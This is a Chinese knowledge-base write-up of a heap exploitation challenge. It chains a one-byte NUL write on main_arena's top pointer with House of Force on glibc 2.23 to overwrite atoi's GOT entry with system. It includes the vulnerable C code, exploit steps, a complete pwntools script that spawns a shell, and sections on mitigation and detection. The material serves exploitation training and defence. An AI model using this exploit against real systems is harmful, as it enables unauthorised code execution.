---
id: binary-pwn-heap-single-null-byte-top-pointer-house-of-force-bss-got
title: 任意单字节 NUL 写把 main_arena top 指针低字节清零，借 mmap 大块与 libc 固定偏移布局假 top（size=-1），House of Force 分配到 bss 后泄并改 GOT atoi→system
type: scenario
domain: binary
path: binary/pwn/heap
technique: heap-null-byte-top-pointer-relocate-house-of-force-bss-got
tags:
- heap
- house-of-force
- null-byte-write
- top-chunk
- main-arena
- got-overwrite
- glibc-2.23
- pwn
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-15'
updated: '2026-12-15'
verification:
  verified_by: V1300
  verified_at: '2026-12-15T11:12:07+08:00'
  notes: 已对照原文及12张图核对：main 中 v3 与 size 解耦的单字节 NUL 写（10）、owner/housen 相邻无 NUL 泄露（11/12）、checksec（09：Partial RELRO、Canary found、NX、No PIE 0x400000）、exp 的 0x5c5b69→Too large→0x200000 mmap、bssp 0x6020c0、got_atoi 0x602058 与原文一致；原文未明写 glibc 版本，2.23 系按推断，affected_versions 留空正确；dedup 候选（unsorted-bin-attack top 改写、house-of-force negative、top-relocate-freehook 等）机制不同，理由成立；无 sources、无 CTF/比赛名、domain=binary 与 path 第一段一致。
url: /docs/binary/pwn/heap/binary-pwn-heap-single-null-byte-top-pointer-house-of-force-bss-got/
draft: false
kb_aliases:
- 单字节空字节写 main_arena top
- top 指针低字节清零
- House of Force bss GOT
- mmap 大块与 libc 固定偏移
- owner/housen 无 NUL 泄露堆地址
- house of force 篡改 GOT atoi system
---

## 一句话结论

菜单堆题里 `size` 首次解析值 `v3` 与实际 `malloc(size)` 用的重读值解耦，最后执行 `*((_BYTE *)housed + v3 - 1) = 0`——形成"任意偏移单字节 NUL 写"；先 `malloc(0x200000)` 走 mmap 拿到与 libc 距离固定的段，把 `housed+v3-1` 精确指到 `main_arena` 的 top 指针最低字节并清零，同时在可控内存布置 `size=0xffffffffffffffff` 的假 top，随后 House of Force 一次大到 bss（0x6020c0）的申请把 top 挪到 bss 覆盖 desc 指针数组、指向 `atoi@got`，泄 libc 后改 GOT `atoi→system`，输入 `sh` 拿 shell；堆地址由 owner/housen 相邻字段无 NUL 结尾的打印泄露获得。

## 原理

- **单字节 NUL 写原始**：

  ```c
  v0 = atoi(s); v3 = v0; size = v0;
  if ((unsigned __int64)v0 > 0x300000) {
      do { myputs("Too large!"); read(0, &s, 0xFF); size = atoi(&s); }
      while (size > 0x300000);
  }
  housed = malloc(size);
  myputs("Give me its description:");
  read(0, housed, size - 1);
  *((_BYTE *)housed + v3 - 1) = 0;    // 写零位置用首次 v3，malloc 用重读后的 size
  ```

  首次输入 >0x300000 时进入 "Too large!" 循环并重读 `size`（直至 ≤0x300000），但 `v3` 保留首次值：实际分配 `size` 与写零偏移 `v3` 解耦，得到 `housed + v3 - 1` 处的单字节 0 写（housed 可控 + v3 取值自由）。
- **为什么能打到 libc**：`malloc(0x200000)` 超过 mmap 阈值，glibc 直接 mmap 一个段，该段与 libc 的距离在同样条件下固定；于是 `housed + 首次 v3 - 1` 可以算出并命中 `main_arena` 的 `top` 指针最低字节（exp：首次 `0x5c5b69` → 实际 `malloc(0x200000)`）。把 top 指针对齐的 0x100 边界低字节清零，相当于将 top 挪到同一区域更低地址（低 8 位变 0），落到攻击者可写数据的位置。
- **假 top**：在可控堆块（housen 0x100 内容）写入 `'b'*0xf8 + p64(0xffffffffffffffff)`，使被重定向的 top 处 size 为极大值，满足 House of Force 的 `nb + MINSIZE <= size` 判断。
- **堆地址泄露**：`read(0, &owner, 0x20)` 与 `housen = malloc(0x100)` 相邻；`show` 打印 owner 时无 NUL 终止会把相邻的 housen 指针一并打出（输入 0x20 字节无 `\x00`）→ heap 地址。
- **House of Force**：top size=-1 后，`addroom(bssp-(heap+0xf0)-0x20)` 申请让新 top 正好停在 `0x6020c0`（bss 指针数组）前 0x20，再 `addroom(0x60)` 返回 bss 地址；`editroom(p64(got_atoi)+p64(got_atoi))` 令 desc 指针指向 `atoi@got(0x602058)`；`show()` 打印 GOT 中的 atoi 地址 → libc 基址 → `system`；`editroom(p64(system))` 覆盖 GOT，最后发送 `'sh'` 触发 `atoi("sh")` → `system("sh")`。
- 保护：Partial RELRO、Canary found、NX enabled、No PIE（0x400000）——GOT 可写、地址固定，适合改 GOT。

## 触发条件

- 旧 glibc（2.29 之前不校验 top size；本例 glibc 2.23 偏移）且存在 `malloc(size)` 用户可控、能申请到 0x200000 级 mmap 分配。
- 程序有"分配大小与写零偏移分离的单字节 NUL 写"（形如 `housed + v3 - 1 = 0`，v3 可先写入超限值触发重读循环）。
- 有可读的堆地址泄露（相邻字段无 NUL 结尾 / 越界打印）与可写指针数组/结构（本例 desc）。
- No PIE/Partial RELRO 下的 GOT 可读可写（或可改为写其它 hook/指针）。

## 利用步骤

1. `name` 填 0x20 字节无 NUL；`house name` 填 `'b'*0xf8+p64(0xffffffffffffffff)`（假 top size）；size 先填 `0x5c5b69`（>0x300000）触发 "Too large!" 后重填 `0x200000` 进入 malloc；description 填 0x30 字节。
2. `show()` 读出 owner 后紧跟的 housen 指针（无 NUL 截断）→ heap 地址。
3. 此时单字节写已把 `main_arena.top` 最低字节清零（指向刚布置的假 top），size=-1 生效。
4. House of Force：`addroom(bssp - (heap+0xf0) - 0x20)`、`addroom(0x60)` → 分配落在 bss `0x6020c0`。
5. `editroom(p64(atoi_got)+p64(atoi_got))` 改 desc 指针；`show()` 读 `atoi@got` 得 atoi 地址 → libc → system。
6. `editroom(p64(system))` 覆盖 `atoi@got`；发送 `'sh'` → `system('sh')`。

## PoC

原文 exp 核心：

```python
from pwn import *
libc = ELF('./myhouse.so')
r = process('./myhouse')

# step1: 单字节 NUL 写 main_arena top 低字节 + 布置假 top size=-1
r.recvuntil('name?');    r.send('a'*0x20)
r.recvuntil('name of your house?'); r.send('b'*0xf8 + p64(0xffffffffffffffff))
r.recvuntil('size of your house?'); r.sendline(str(0x5c5b69))   # v3（首次）
r.recvuntil('Too large!'); r.sendline(str(0x200000))            # 实际 malloc(size) -> mmap
r.recvuntil('Give me its description:'); r.send('c'*0x30)

# step2: 泄露 heap（owner 无 NUL 截断带出 housen 指针）
show(); r.recvuntil('a'*0x20)
heap = u64(r.recvline()[:-1].ljust(8,'\x00'))

# step3: House of Force 到 bss
bssp = 0x6020c0
addroom(bssp - (heap + 0xf0) - 0x20)
addroom(0x60)

# step4: 泄 GOT 并改 atoi -> system
got_atoi = 0x602058
editroom(p64(got_atoi) + p64(got_atoi))
show(); r.recvuntil('And description:\n')
atoi = u64(r.recvline()[:-1].ljust(8,'\x00'))
sys = atoi - libc.symbols['atoi'] + libc.symbols['system']
editroom(p64(sys))
r.sendline('sh')
r.interactive()
```

说明：分步细节（0x5c5b69 首次值、0x200000 mmap 段与 libc 固定偏移、假 top 位置）依赖目标 libc/环境，原文未给推导过程，复现需按实际 libc 校准偏移。

## 变体与关联

- House of Force 经典（改 top size 后打 `__malloc_hook`）：[[binary-pwn-heap-house-of-force-topchunk-to-malloc-hook]]；负向申请回退堆基址：[[binary-pwn-heap-house-of-force-negative-request-heap-start-pointer-table]]。
- 改 main_arena top 指针的其它路子：[[binary-pwn-heap-glibc223-top-relocate-freehook-system]]（fastbin dup 改 top → free_hook）、[[binary-pwn-heap-unsorted-bin-attack-main-arena-top-pointer-got-hijack]]（unsorted bin attack 把 top 写进数组 → 改 top → GOT）。
- 其它 house-of-force 变体：[[binary-pwn-heap-house-of-force-negative-alloc-tcache-header-poison-malloc-hook]]。
- 边界：glibc 2.29+ 对 top size 做合理性校验（House of Force 失效）、mmap 段与 libc 的相对位置随版本/ASLR 变化需校准；Canary/NX 下不能直接栈溢出或执行 shellcode。

## 检测与防御

- 程序侧：`atoi` 得到的 size 必须持续复用同一变量（不要在 "Too large!" 重读时把首次值留在 v3）；校验 `size>0` 且对 `size-1` 写零偏移用真实分配大小；owner/housen 输出用定长或补 NUL。
- 缓解：Full RELRO（GOT 只读）、PIE、glibc 2.29+（top size 校验）、到 2.34+ 移除钩子。
- 检测线索：malloc 大小与初期解析值不一致、超大 mmap 申请（0x200000 级）后紧跟 top 指针改变、GOT 中 atoi 被改写为 system。
